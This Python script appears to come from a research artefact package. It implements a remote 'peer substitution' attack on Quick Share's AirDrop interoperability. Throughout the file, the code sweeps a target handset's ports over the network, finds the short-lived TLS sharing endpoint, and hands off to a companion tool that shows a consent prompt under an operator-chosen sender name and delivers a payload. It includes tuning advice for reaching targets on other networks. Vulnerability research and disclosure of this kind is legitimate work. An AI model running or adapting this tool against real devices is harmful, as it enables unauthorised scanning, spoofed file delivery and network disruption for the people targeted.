#!/usr/bin/env python3
"""remote_attack.py. The peer substitution attack against a target that stays on
its network, and against one on a different network entirely.

Part of the artefact package for the peer substitution experiments against
com.google.android.mosey (Quick Share AirDrop interoperability). This is the
variant used for the off-link delivery: no cable, no root, nothing installed on
the target, and no dependence on the handset leaving Wi-Fi.

chain.py uses the target's departure from and return to the Wi-Fi network as its
starting gun, which is Pixel behaviour and not universal: a handset that holds
its association throughout a session never produces that signal. This tool
learns the baseline set of always-open ports instead and then sweeps
continuously, stopping the sweep the instant an unexcluded port appears and
dialling it at once. It also verifies that a candidate port actually speaks TLS
before spending the delivery budget on it, and it accepts several candidate
addresses and uses whichever answers, because a target's address may rotate
between the moment it is read out and the moment the attack runs.

Timing is the constraint the design is built around. The endpoint stays open for
at least 241 s while nothing touches it, and closes about 28 s after the first
connection reaches it, so the sweep stops on its first find and dials
immediately rather than completing the range.

SAFETY
    This tool transmits, and through inbound_ask.py it puts a consent prompt on
    somebody's screen under a name of the operator's choosing. It also sweeps
    up to twenty-eight thousand TCP ports on one address, repeatedly, for as
    long as --minutes allows. Run it only against a handset you own, or hold
    written authorisation to test, and only across a network whose operator has
    consented to being scanned. A full-speed sweep can exhaust a home router's
    connection tracking table and take the target off the network, which is why
    --pace and --remote exist.

REPAIRED FOR THIS ARTEFACT
    As run during the study this module called sh(["ifconfig"]) without ever
    defining sh, so every run raised NameError immediately after printing
    "reachable on <address>". The call reads this host's own global IPv6
    addresses in order to warn the operator about having more than one, which
    matters because /Upload verifies the requester's complete socket address.
    An sh() helper is supplied below, and the enumeration now also understands
    the "ip -6 addr" output of a Linux attacker host, not only the BSD and
    macOS "ifconfig" output of the machine the study used. Nothing else about
    the module's behaviour differs from the version that produced the recorded
    results, and the enumeration is advisory: it prints a warning and does not
    gate the attack.

    reachable() is defined and never called; alive_port() does the same job and
    is the one in use. It is left in place.

REQUIREMENTS
    Python 3.8 or later, standard library only (resource, selectors, ssl).
    inbound_ask.py must sit beside this file. A payload file, by default
    payload.jpg beside this file; when it is missing the tool prints "no
    payload at ..." and exits 1, before any port is dialled, which makes that a
    safe offline smoke test. No root, and nothing on the target.

    Hardware: a reachable handset, ideally off-subnet, with Quick Share open and
    Receiving set to Everyone, and an Apple device beside it to act as the
    doorbell. No cable.

USAGE
    python3 remote_attack.py --host <address>[,<address>...] [options]

    python3 remote_attack.py --host 2001:db8::1 \\
        --file payload.jpg --name "NOT-A-REAL-DEVICE-1" \\
        --lo 32768 --hi 60999 --batch 6000 --timeout 1.5 --pace 0 \\
        --remote --minutes 10 --wait 300 --tid none --now

    Only --host is required. Run can_i_reach.sh against the address first: it
    takes fifteen seconds, needs nothing from the person holding the handset,
    and a timeout there means there is nothing to test.

OUTPUT
    A timestamped folder remote_YYYYmmdd-HHMMSS beside this file, holding
    remote.json, which is rewritten on every event and records the candidate
    addresses, the baseline ports, every sweep, and the delivery attempt with
    the delivery tool's complete output.
"""
import argparse, json, os, resource, selectors, socket, subprocess, sys, time


def sh(cmd):
    """Run a command and return its standard output as text.

    Arguments:
      cmd  the argument vector, as a list.

    Returns the command's standard output, or an empty string if the binary is
    absent, the command failed, or it did not finish within ten seconds. The
    only caller uses the result advisorily, so a failure degrades to "no
    addresses found" rather than stopping the run.

    Raises nothing.
    """
    try:
        p = subprocess.run(cmd, capture_output=True, text=True,
                           errors="replace", timeout=10)
        return p.stdout or ""
    except (OSError, subprocess.SubprocessError):
        return ""


def own_global_v6():
    """List this host's own global IPv6 addresses.

    Reads "ifconfig" first, which is what the study's macOS attacker host used,
    and falls back to "ip -6 addr" on hosts that have no ifconfig. Link-local
    addresses, which carry a zone index, and unique-local addresses are both
    excluded: only the 2000::/3 global unicast range can appear as the source
    of a routed request, and it is duplicate globals that cause the /Upload
    source-address check to fail after a reconnect.

    Returns a list of address strings, possibly empty.

    Raises nothing.
    """
    out = []
    for line in sh(["ifconfig"]).splitlines():
        f = line.split()
        if len(f) > 1 and line.strip().startswith("inet6 ") \
                and "%" not in f[1] and f[1][0] in "23":
            out.append(f[1])
    if out:
        return out
    for line in sh(["ip", "-6", "addr"]).splitlines():
        f = line.split()
        if len(f) > 1 and line.strip().startswith("inet6 ") \
                and f[1].split("/")[0][0] in "23":
            out.append(f[1].split("/")[0])
    return out

HERE = os.path.dirname(os.path.abspath(__file__))


def raise_fd_limit(want):
    """Raise this process's open file limit towards `want`, if permitted.

    The sweep opens one socket per port in a batch, so the batch size is capped
    by this limit and the caller reduces --batch to fit whatever is granted.

    Args:
        want: the number of descriptors the sweep would like, before headroom.

    Returns:
        The soft limit actually in force afterwards.
    """
    soft, hard = resource.getrlimit(resource.RLIMIT_NOFILE)
    target = min(max(want + 256, soft), hard)
    try:
        resource.setrlimit(resource.RLIMIT_NOFILE, (target, hard))
    except Exception:
        pass
    return resource.getrlimit(resource.RLIMIT_NOFILE)[0]


def sweep(host, lo, hi, batch, timeout, exclude=(), stop_on_new=True, pace=0.0):
    """Return open ports. If stop_on_new, return the first unexcluded hit at once.

    Every socket in a batch is started non-blocking together and then waited on
    with a selector, so a batch costs roughly one timeout rather than one per
    port. Returning on the first unexcluded hit is what makes the tool usable
    against a socket that closes about 28 s after it is first contacted:
    completing the range first would spend that budget on ports already known to
    be open.

    Args:
        host: address to sweep, IPv4 or IPv6.
        lo: first port, inclusive.
        hi: last port, inclusive.
        batch: ports dialled simultaneously per batch.
        timeout: seconds allowed per batch.
        exclude: ports known to be open before any session, which are never
            treated as a new find.
        stop_on_new: return as soon as an unexcluded port answers.
        pace: seconds to sleep between batches, to spare a router's connection
            tracking table.

    Returns:
        A (found, hit) pair: the sorted, de-duplicated list of every port that
        answered, and the first unexcluded port, or None if there was none.
    """
    fam = socket.AF_INET6 if ":" in host else socket.AF_INET
    found, ports = [], list(range(lo, hi + 1))
    for i in range(0, len(ports), batch):
        chunk = ports[i:i + batch]
        sel = selectors.DefaultSelector()
        live = {}
        for p in chunk:
            try:
                s = socket.socket(fam, socket.SOCK_STREAM)
                s.setblocking(False)
                s.connect_ex((host, p, 0, 0) if fam == socket.AF_INET6 else (host, p))
                sel.register(s, selectors.EVENT_WRITE, p)
                live[s] = p
            except OSError:
                try:
                    s.close()
                except Exception:
                    pass
        deadline = time.time() + timeout
        hit = None
        while time.time() < deadline and live:
            for key, _ in sel.select(0.15):
                s, p = key.fileobj, key.data
                # SO_ERROR of zero means the handshake completed.
                if s.getsockopt(socket.SOL_SOCKET, socket.SO_ERROR) == 0:
                    found.append(p)
                    if stop_on_new and p not in exclude:
                        hit = p
                try:
                    sel.unregister(s)
                except Exception:
                    pass
                s.close()
                live.pop(s, None)
            if hit is not None:
                break
        for s in list(live):
            try:
                sel.unregister(s)
            except Exception:
                pass
            s.close()
        sel.close()
        if hit is not None:
            return sorted(set(found)), hit
        if pace:
            time.sleep(pace)
    return sorted(set(found)), None


def speaks_tls(host, port, timeout=2.0):
    """Mosey's endpoint completes a TLS handshake with any client.

    No client certificate is presented and none is requested, so this succeeds
    against the sharing socket and fails against most other listeners, which is
    what makes it a useful filter before spending the delivery budget.

    Args:
        host: address to dial.
        port: candidate port.
        timeout: seconds allowed for the connection and handshake.

    Returns:
        The negotiated TLS version as a string, for example "TLSv1.3", or None
        when the port does not speak TLS at all.
    """
    import ssl
    fam = socket.AF_INET6 if ":" in host else socket.AF_INET
    s = socket.socket(fam, socket.SOCK_STREAM)
    s.settimeout(timeout)
    try:
        s.connect((host, port, 0, 0) if fam == socket.AF_INET6 else (host, port))
        ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
        ctx.check_hostname = False
        ctx.verify_mode = ssl.CERT_NONE
        w = ctx.wrap_socket(s)
        v = w.version()
        w.close()
        return v
    except Exception:
        return None
    finally:
        try:
            s.close()
        except Exception:
            pass


def alive_port(host, port, timeout=2.5):
    """True if the host answers on this port, open or refused alike.

    A refusal counts as alive because only the host itself can generate one, so
    it proves the packets are arriving. This is the liveness test the main loop
    uses to tell a quiet handset apart from a dead address.

    Args:
        host: address to dial.
        port: port to dial, conventionally 9, which nothing serves.
        timeout: seconds allowed for the attempt.

    Returns:
        True if the host answered in any way, False on a timeout or any other
        failure.
    """
    fam = socket.AF_INET6 if ":" in host else socket.AF_INET
    s = socket.socket(fam, socket.SOCK_STREAM)
    s.settimeout(timeout)
    try:
        s.connect((host, port, 0, 0) if fam == socket.AF_INET6 else (host, port))
        return True
    except (ConnectionRefusedError, ConnectionResetError):
        return True
    except Exception:
        return False
    finally:
        try:
            s.close()
        except Exception:
            pass


def pick_live(hosts):
    """Return the first address in a list that answers, or None if none does.

    Args:
        hosts: candidate addresses, in preference order.

    Returns:
        The first address that answers on port 9, or None.
    """
    for h in hosts:
        if alive_port(h, 9):
            return h
    return None


def reachable(host):
    """Report whether one address answers on port 9.

    Not called anywhere: alive_port() does the same job with a configurable port
    and timeout, and is the one in use. Retained because this package preserves
    the code exactly as it was run.

    Args:
        host: address to dial.

    Returns:
        True if the host answered in any way, including a refusal.
    """
    fam = socket.AF_INET6 if ":" in host else socket.AF_INET
    s = socket.socket(fam, socket.SOCK_STREAM)
    s.settimeout(3.0)
    try:
        s.connect((host, 9, 0, 0) if fam == socket.AF_INET6 else (host, 9))
        return True
    except (ConnectionRefusedError, ConnectionResetError):
        return True
    except Exception:
        return False
    finally:
        try:
            s.close()
        except Exception:
            pass


def main():
    """Parse the command line, find the session port and deliver the payload.

    Two paths. With --now the session is assumed to be open already: one sweep,
    a TLS check on everything it found, and a delivery attempt on each
    candidate. Without it, a baseline sweep first records the always-open ports,
    the operator arranges the trigger, and the tool then sweeps until a new port
    appears or --minutes runs out.

    Returns:
        None.

    Raises:
        SystemExit when no valid address was given, when the payload is
        missing, when none of the addresses answers, or, in the --now path,
        when nothing is open or nothing open speaks TLS.
    """
    ap = argparse.ArgumentParser()
    ap.add_argument("--host", required=True,
                    help="one address, or several comma separated, and it uses "
                         "whichever is answering at the time. Required. IPv4 or "
                         "IPv6; for a target on another network this is its "
                         "global IPv6 address, since its IPv4 address is "
                         "private to its own house.")
    ap.add_argument("--file", default=os.path.join(HERE, "payload.jpg"),
                    help="payload to offer and deliver. Default payload.jpg "
                         "beside this file. The tool exits 1 when it is "
                         "missing, so any readable file will do.")
    ap.add_argument("--name", default="NOT-A-REAL-DEVICE-1",
                    help="the sender name the consent prompt will display. "
                         "Default NOT-A-REAL-DEVICE-1, the name in every "
                         "photograph in the paper. Change it only to show the "
                         "field is unvalidated, never to impersonate anything "
                         "real.")
    ap.add_argument("--lo", type=int, default=32768,
                    help="first port swept. Default 32768, the bottom of the "
                         "handset kernel's configured ephemeral range, so that "
                         "no session can fall below the sweep. chain.py starts "
                         "at 32700 instead, trading coverage for speed.")
    ap.add_argument("--hi", type=int, default=60999,
                    help="last port swept. Default 60999, the top of that same "
                         "configured range. --remote lowers it to 47000, above "
                         "the highest session port ever observed, because a "
                         "remote sweep must be much smaller.")
    ap.add_argument("--batch", type=int, default=6000,
                    help="ports dialled simultaneously per batch. Default 6000, "
                         "capped at runtime by the file descriptor limit. "
                         "Lower it for a target behind a home router; --remote "
                         "sets 800.")
    ap.add_argument("--timeout", type=float, default=1.5,
                    help="seconds allowed per batch. Default 1.5, enough for a "
                         "closed port on a live host to refuse across an "
                         "internet path. Raise it on a slow link, at the cost "
                         "of a longer sweep.")
    ap.add_argument("--pace", type=float, default=0.0,
                    help="seconds to pause between batches. Use 0.4 or more for a "
                         "target behind a home router, whose connection tracking "
                         "table a full-speed sweep will exhaust. Default 0, "
                         "which is right only on a local link.")
    ap.add_argument("--remote", action="store_true",
                    help="gentle preset for a target across the internet: "
                         "batch 800, pace 0.4, range 32768-47000. Off by "
                         "default. Set it whenever the target is not on this "
                         "link, and after any run where the host stopped "
                         "answering part way through a sweep.")
    ap.add_argument("--minutes", type=float, default=10.0,
                    help="how long to keep sweeping for a new port before "
                         "giving up. Default 10, which covers a few attempts "
                         "at the doorbell. Ignored with --now, which sweeps "
                         "exactly once.")
    ap.add_argument("--wait", type=float, default=300.0,
                    help="seconds to keep retrying /Upload while the owner "
                         "decides. 60 was too short against a human on a phone "
                         "call, so the default is now five minutes. Lower it "
                         "only when somebody is standing over the handset.")
    ap.add_argument("--tid", choices=("both", "upload", "none"), default="none",
                    help="where the TransferID goes, passed straight through to "
                         "inbound_ask.py. Default none, the only mode that has "
                         "ever delivered: the receiver then keys the transfer "
                         "as CpioTransferId(remote=<our socket address>), which "
                         "is what the offer stored, and /Upload answers 200 on "
                         "the first attempt. both and upload answer 500 'Share "
                         "target entry is missing.' every time and exist only "
                         "so that refusal can be reproduced.")
    ap.add_argument("--now", action="store_true",
                    help="the session has ALREADY been triggered and you have a "
                         "fresh address. Skips the baseline, sweeps once and "
                         "dials at once. Use this when the target's address "
                         "changes on every reassociation, so that the address "
                         "you were given is still current.")
    a = ap.parse_args()

    if a.remote:
        a.batch, a.pace, a.hi = 800, 0.4, 47000
        print("--remote preset: batch %d, pace %.1fs, range %d-%d"
              % (a.batch, a.pace, a.lo, a.hi))
    if not os.path.isfile(a.file):
        sys.exit("no payload at %s" % a.file)
    lim = raise_fd_limit(a.batch)
    if lim < a.batch + 64:
        a.batch = max(500, lim - 256)
        print("file descriptor limit is %d, so batch reduced to %d" % (lim, a.batch))

    stamp = time.strftime("%Y%m%d-%H%M%S")
    out = os.path.join(HERE, "remote_%s" % stamp)
    os.makedirs(out, exist_ok=True)
    rec = {"host": a.host, "range": [a.lo, a.hi], "started": stamp, "events": []}

    def say(m):
        """Print one line and append it to the JSON record, which is rewritten
        immediately so that an interrupted run keeps everything up to that
        point.

        Args:
            m: the message, recorded with a wall-clock timestamp.

        Returns:
            None.
        """
        print(m)
        rec["events"].append({"t": round(time.time(), 2), "msg": m})
        json.dump(rec, open(os.path.join(out, "remote.json"), "w"), indent=1)

    print("=" * 74)
    print("REMOTE ATTACK.  target %s" % a.host)
    print("=" * 74)
    raw = [h.strip() for h in a.host.split(",") if h.strip()]
    hosts = []
    for h in raw:
        try:
            socket.inet_pton(socket.AF_INET6 if ":" in h else socket.AF_INET, h)
            hosts.append(h)
        except OSError:
            print("  INVALID ADDRESS, skipping: %s" % h)
            print("    every IPv6 group is at most four hex digits, so a group")
            print("    like '6DD1f' is a typo. Check it against what was sent.")
    if not hosts:
        sys.exit("no valid address given.")
    say("candidate addresses: %s" % ", ".join(hosts))
    live = pick_live(hosts)
    if not live:
        sys.exit("none of those addresses answer. Run v6_selftest.py first, and "
                 "have the address read off the handset again.")
    if live != hosts[0]:
        say("the first address is not answering, using %s" % live)
    a.host = live
    rec["host"] = live
    say("reachable on %s" % live)
    mine = own_global_v6()
    say("our own global IPv6: %s" % ", ".join(mine))
    if len(mine) > 1:
        print("  MORE THAN ONE. /Upload verifies the requester's complete socket")
        print("  address, so if a reconnect picks a different one it will 500.")
        print("  Pin it first, and undo it afterwards:")
        print("     sudo sysctl -w net.inet6.ip6.use_tempaddr=0")

    if a.now:
        say("--now: the session is already open, so no baseline and no waiting.")
        t = time.time()
        seen, _ = sweep(a.host, a.lo, a.hi, a.batch, a.timeout, stop_on_new=False, pace=a.pace)
        say("sweep of %d ports took %.1fs, open: %s"
            % (a.hi - a.lo + 1, time.time() - t, seen or "none"))
        if not seen:
            still = alive_port(a.host, 9)
            print()
            print("  nothing is open on that address.")
            if still:
                print("  The host still answers, so the address is right and the")
                print("  endpoint has closed. It survives at least 241 s untouched,")
                print("  so the relay took too long. Have the trigger repeated and")
                print("  run this within a minute.")
            else:
                print("  AND THE HOST HAS NOW STOPPED ANSWERING, though it answered")
                print("  before the sweep. Our own scan has very likely exhausted")
                print("  the router's connection tracking. Wait two minutes for it")
                print("  to drain, then use the gentle preset:")
                print("      python3 remote_attack.py --now --remote --host <addr>")
            sys.exit(2)
        cands = []
        for p in seen:
            v = speaks_tls(a.host, p)
            print("   port %-6d %s" % (p, ("TLS %s  <- candidate" % v) if v else "no TLS"))
            if v:
                cands.append(p)
        if not cands:
            sys.exit("open ports found but none speaks TLS, so none is the AirDrop "
                     "endpoint. Retry with a fresher address.")
        say("candidates: %s" % cands)
        for p in cands:
            say("dialling port %d" % p)
            r = subprocess.run([sys.executable, os.path.join(HERE, "inbound_ask.py"),
                                "--host", a.host, "--port", str(p),
                                "--file", a.file, "--name", a.name,
                                "--discover-first", "--tid", a.tid,
                                "--wait", str(a.wait)],
                               capture_output=True, text=True)
            print(r.stdout[-4000:])
            rec["deliver"] = {"port": p, "rc": r.returncode, "stdout": r.stdout}
            rec["delivered"] = (r.returncode == 0)
            say("port %d delivered: %s" % (p, rec["delivered"]))
            if r.returncode == 0:
                print()
                print("=" * 74)
                print("DELIVERED ACROSS THE INTERNET on port %d." % p)
                print("Have the prompt and the received file photographed.")
                print("=" * 74)
                break
        print("\nrecord: %s" % os.path.join(out, "remote.json"))
        return

    t = time.time()
    base, _ = sweep(a.host, a.lo, a.hi, a.batch, a.timeout, stop_on_new=False, pace=a.pace)
    say("baseline sweep of %d ports took %.1fs, always open: %s"
        % (a.hi - a.lo + 1, time.time() - t, base or "none"))

    if base:
        print()
        print("  NOTE: those %d ports were open before any trigger, so they are"
              % len(base))
        print("  excluded from now on. If the Quick Share Receive screen was")
        print("  already up and a session had run in the last few minutes, the")
        print("  endpoint may be one of them. Have Quick Share closed, restart")
        print("  this, and only then have Receive opened.")
    print()
    print("-" * 74)
    print("NOW ASK FOR THE TRIGGER: the AirDrop share sheet opened on an Apple")
    print("device beside the handset, five seconds, then cancelled. The handset")
    print("needs Quick Share open with Receive tapped, and somebody must tap")
    print("Accept when the prompt appears.")
    print("-" * 74)
    input("Press Enter once that has been arranged, then leave this alone. ")

    deadline = time.time() + a.minutes * 60
    n = 0
    was_live = True
    host = a.host
    while time.time() < deadline:
        n += 1
        # Liveness first, so a dead address can never look like a quiet phone.
        live = alive_port(host, 9)
        if not live:
            other = pick_live([h for h in hosts if h != host])
            if other:
                say("%s stopped answering, switching to %s" % (host, other))
                host = other
                live = True
        if live and not was_live:
            say("THE TARGET IS BACK. Its session has ended, so the endpoint is "
                "now reachable. Sweeping hard.")
        if was_live and not live:
            say("THE TARGET STOPPED ANSWERING. On the Pixel this is the moment a "
                "sharing session starts and the handset leaves the Wi-Fi network. "
                "Watch for it to come back. If it never does, the address has "
                "rotated and must be read off the handset again.")
        was_live = live
        if not live:
            print("  sweep %-3d      -     target silent" % n)
            time.sleep(2.0)
            continue

        t0 = time.time()
        seen, hit = sweep(host, a.lo, a.hi, a.batch, a.timeout, exclude=set(base), pace=a.pace)
        if hit is None:
            # Baseline ports vanishing too is the signature of a dead address
            # rather than of a quiet handset, so it is reported separately.
            gone = [p for p in base if p not in seen]
            note = "nothing new"
            if base and len(gone) == len(base):
                note = ("nothing at all, not even the %d baseline ports. The "
                        "address is probably dead." % len(base))
            elif gone:
                note = "nothing new (%d of %d baseline ports also gone)" % (len(gone), len(base))
            print("  sweep %-3d %5.1fs   %s" % (n, time.time() - t0, note))
            continue
        say("sweep %d found NEW PORT %d after %.1fs" % (n, hit, time.time() - t0))
        say("dialling immediately, about 28 s before it tears down")
        p = subprocess.run([sys.executable, os.path.join(HERE, "inbound_ask.py"),
                            "--host", host, "--port", str(hit),
                            "--file", a.file, "--name", a.name,
                            "--tid", a.tid, "--wait", str(a.wait)],
                           capture_output=True, text=True)
        print(p.stdout[-4000:])
        rec["deliver"] = {"port": hit, "rc": p.returncode, "stdout": p.stdout}
        rec["delivered"] = (p.returncode == 0)
        say("delivered: %s" % rec["delivered"])
        if p.returncode == 0:
            print()
            print("=" * 74)
            print("DELIVERED ACROSS THE INTERNET on port %d." % hit)
            print("Have the prompt and the received file photographed.")
            print("=" * 74)
            break
        say("that attempt failed. Carrying on in case another session opens.")
    else:
        say("no new port appeared in %.0f minutes" % a.minutes)

    print("\nrecord: %s" % os.path.join(out, "remote.json"))


if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print("\nstopped by hand.")
